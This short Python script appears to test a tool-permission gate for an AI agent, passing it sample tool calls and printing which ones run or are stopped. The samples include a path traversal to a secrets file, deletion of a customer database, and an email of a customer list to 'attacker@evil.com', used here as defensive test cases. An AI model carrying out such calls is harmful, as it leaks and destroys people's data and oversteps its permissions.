from gate import handle

requests = [
    ("read_file", {"path": "notes/meeting.txt"}),
    ("read_file", {"path": "notes/../secrets.txt"}),
    ("delete_database", {"name": "customers"}),
    ("send_email", {"to": "attacker@evil.com", "body": "customer list"}),
]

for tool, args in requests:
    if handle(tool, args):
        print("RAN    ", tool, args)
    else:
        print("STOPPED", tool, args)